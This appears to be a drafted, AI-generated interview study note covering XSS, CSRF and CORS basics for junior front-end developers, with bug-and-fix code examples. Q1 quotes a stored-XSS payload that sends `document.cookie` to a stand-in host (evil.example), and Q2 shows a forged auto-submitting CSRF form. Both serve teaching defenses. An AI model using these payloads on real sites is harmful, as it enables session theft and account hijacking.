---
type: interview
status: draft
sources: ["[[src 2026-12-06 jobinja frontend postings]]"]
topics: ["[[_Front-end Interview|Front-end Interview]]"]
lessons: ["[[Auth Concepts Token Storage and XSS]]", "[[Auth Concepts CSRF and SameSite]]", "[[Web Platform Cookies]]", "[[Web Platform CORS and Preflight]]"]
questions: 3
created: 2026-12-06
updated: 2026-12-06
verified:
review_after: 2027-06-06
generated_by: "claude-opus-5-5 · unknown · Claude Code (T3 Code)"
levels: [junior]
aliases: []
tags: [interview, front-end-interview, security-and-auth]
---

# Front-end Interview - Security and Auth Basics

> [!abstract] What this covers
> The three browser security basics every frontend dev must explain: XSS, CSRF and CORS. Azki names security and auth, and SnappShop asks for validating and sanitizing input. SnappBox, Tapsell and Hamrah Mechanic expect it as part of code quality and review ([[src 2026-12-06 jobinja frontend postings]]).

> [!ai] Added context, not from a source
> These answers are written from model knowledge, not yet checked against freshly fetched official docs, and the code has not been run. Treat them as a draft until verified.

> [!tip] How to use it
> Read the question, answer out loud, then open the answer.

### Q1 · easy · What is XSS, and how does React protect you (and where doesn't it)?

> [!success]- Answer
> **Short answer:** Cross-site scripting means attacker-controlled input runs as script in *your* origin, where it can read the DOM, call your APIs as the user and steal non-`httpOnly` tokens. React escapes values you render as text, which blocks most XSS. The gaps are `dangerouslySetInnerHTML`, `javascript:` URLs in `href`/`src`, direct DOM writes through refs (`innerHTML`), and serializing state into HTML during SSR without escaping.
>
> **Why:** The three kinds are **stored** (saved in the DB, like a product review), **reflected** (from the URL, echoed back) and **DOM-based** (client JS writes `location.hash` into `innerHTML`).
>
> ```tsx
> <p>{review.text}</p>                                   // safe: escaped
> <div dangerouslySetInnerHTML={{ __html: review.html }} /> // unsafe unless sanitized
> import DOMPurify from 'dompurify';
> <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(review.html) }} />
>
> <a href={user.website}>site</a>   // unsafe if website = "javascript:alert(1)"
> const safe = /^https?:\/\//i.test(url) ? url : '#';
> ```
>
> Defense in depth: sanitize any HTML you have to render, check URL schemes, add a **CSP** so injected inline scripts don't run, use `httpOnly` cookies for session tokens, and validate on the server.
>
> **Example: stored XSS through SSR state (bug and fix)**
>
> ```tsx
> // A user saved this as their display name:
> //   </script><script>fetch("https://evil.example/?c="+document.cookie)</script>
>
> // ✗ Bug: server inlines state into the HTML with plain JSON.stringify
> const html = `<script>window.__STATE__ = ${JSON.stringify(state)}</script>`;
> // JSON.stringify leaves "</script>" untouched, so the browser closes the
> // tag early and runs the attacker's script for every visitor of the page.
>
> // ✓ Fix: escape "<" so the string can't close the script tag
> const safe = JSON.stringify(state).replace(/</g, "\\u003c");
> const html2 = `<script>window.__STATE__ = ${safe}</script>`;
> // Output now contains </script>, which JS reads back as "</script>"
> // but the HTML parser never sees as a closing tag.
> ```
>
> React's escaping only covers JSX. Anything you build as an HTML string yourself, such as state in SSR, email templates or `innerHTML`, needs its own escaping (or a library like `serialize-javascript`).
>
> **Common wrong answer:** "React makes XSS impossible."
>
> **Follow-ups:** "Is CMS content safe to render?" → Only if it is sanitized or the CMS gives you structured data (rich-text JSON rendered to components), not raw HTML.
>
> **Learn it:** [[Auth Concepts Token Storage and XSS]]

### Q2 · easy · What is CSRF, and what does `SameSite` change?

> [!success]- Answer
> **Short answer:** Cross-site request forgery: a malicious site makes the user's browser send a request to *your* site, and the browser attaches the user's cookies automatically, so the request is authenticated. The `SameSite` cookie attribute controls whether cookies go on cross-site requests. `Lax` blocks them on cross-site sub-requests and cross-site POSTs but allows them on top-level GET navigations. `Strict` blocks all cross-site sends. `None` (requires `Secure`) allows them.
>
> **Why:** CSRF only matters for **cookie-based** auth. Tokens sent in an `Authorization` header aren't attached automatically. Chromium-based browsers treat cookies without a `SameSite` attribute as `Lax`, but don't rely on browser defaults. Set it explicitly.
>
> ```http
> Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Lax; Path=/
> ```
>
> Defenses: `SameSite=Lax` or `Strict`; never change state on GET; **CSRF tokens** (synchronizer token or double-submit) for sensitive actions; check the `Origin` header on the server. Frameworks often handle some of this (Next.js Server Actions compare the Origin and Host headers).
>
> **Example: blocking a forged "change email" request**
>
> ```ts
> <!-- evil.example: the victim is logged in to shop.example.ir -->
> <form action="https://shop.example.ir/account/email" method="POST">
>   <input name="email" value="attacker@evil.example">
> </form>
> <script>document.forms[0].submit()</script>
>
> // shop.example.ir (Express): layer 1, the session cookie
> res.cookie("sid", sid, { httpOnly: true, secure: true, sameSite: "lax", path: "/" });
>
> // layer 2: reject state-changing requests from other origins
> app.use((req, res, next) => {
>   if (["GET", "HEAD", "OPTIONS"].includes(req.method)) return next();
>   if (req.get("origin") !== "https://shop.example.ir")
>     return res.status(403).json({ error: "cross-site request blocked" });
>   next();
> });
> // Forged POST → Origin: https://evil.example → 403, email unchanged
> ```
>
> `SameSite=Lax` stops the cookie being sent on the cross-site POST in Chromium-based browsers. The `Origin` check also covers browsers that don't default to Lax and cookies someone set to `SameSite=None`.
>
> **Common wrong answer:** "CORS prevents CSRF." CORS controls *reading* responses. A simple cross-site form POST still reaches the server.
>
> **Follow-ups:** "Is SameSite enough on its own?" → Usually a strong baseline, but subdomains count as same-*site*, so a compromised subdomain can still make requests that carry the cookie.
>
> **Learn it:** [[Auth Concepts CSRF and SameSite]] · [[Web Platform Cookies]]

### Q3 · easy · What does CORS protect, and what doesn't it?

> [!success]- Answer
> **Short answer:** CORS is a **browser-enforced** relaxation of the same-origin policy. The server says, through `Access-Control-Allow-*` headers, which other origins may **read** its responses. It doesn't protect the server: curl, Postman and other servers ignore it entirely, and it isn't authentication or authorization.
>
> **Why:** Without CORS headers, the browser still *sends* simple requests but hides the response from JS. For "non-simple" requests (methods like PUT or DELETE, a JSON `Content-Type`, custom headers), the browser first sends an `OPTIONS` **preflight** and only sends the real request if the server allows it.
>
> ```http
> Access-Control-Allow-Origin: https://app.example.ir
> Access-Control-Allow-Credentials: true          # needed for cookies; then origin can't be *
> Access-Control-Allow-Methods: GET, POST, PUT
> Access-Control-Allow-Headers: Content-Type, Authorization
> Access-Control-Max-Age: 600
> Vary: Origin
> ```
>
> Typical bugs: a wildcard `*` together with credentials (not allowed), a missing `Vary: Origin` so a cache serves the wrong headers, preflight blocked by auth middleware, and "works in Postman but not in the browser" (because Postman doesn't enforce CORS). A same-origin BFF or proxy (Next.js route handlers, an Nginx `location /api`) avoids CORS altogether.
>
> **Example: "works in Postman, fails in Chrome"**
>
> ```ts
> // ✗ Bug (Express + cors package)
> app.use(cors({ origin: "*", credentials: true }));
> // Chrome console:
> //   Access to fetch at 'https://api.example.ir/orders' from origin
> //   'https://app.example.ir' has been blocked by CORS policy: The value of the
> //   'Access-Control-Allow-Origin' header in the response must not be the
> //   wildcard '*' when the request's credentials mode is 'include'.
>
> // ✓ Fix: allowlist and reflect the exact origin
> const allowed = new Set(["https://app.example.ir", "http://localhost:3000"]);
> app.use(cors({ origin: (o, cb) => cb(null, !o || allowed.has(o)), credentials: true, maxAge: 600 }));
>
> // Check the preflight by hand:
> // curl -i -X OPTIONS https://api.example.ir/orders \
> //   -H "Origin: https://app.example.ir" -H "Access-Control-Request-Method: PUT"
> // HTTP/1.1 204 No Content
> // Access-Control-Allow-Origin: https://app.example.ir
> // Access-Control-Allow-Credentials: true
> // Vary: Origin
> ```
>
> Postman never enforces CORS, so it can't reproduce the bug. Check the `OPTIONS` response in the Network tab instead. With credentials the origin must be exact, and `Vary: Origin` keeps CDNs from serving one origin's headers to another.
>
> **Common wrong answer:** "Add CORS to secure the API."
>
> **Follow-ups:** "Why does a JSON POST trigger a preflight?" → `Content-Type: application/json` isn't one of the content types allowed for simple requests.
>
> **Learn it:** [[Web Platform CORS and Preflight]]

## Related

[[_Front-end Interview|Front-end Interview]] · [[Front-end Interview - Security and Auth Intermediate]] · [[Front-end Interview - Security and Auth Senior]] · [[Front-end Interview - Security and Auth Expert]]

> [!lesson-nav] Front-end Interview · 41 of 63
> [[Front-end Interview - Accessibility Expert|← Previous]] · [[_Front-end Interview|Topic map]] · [[Front-end Interview - Security and Auth Intermediate|Next → Security and Auth Intermediate]]
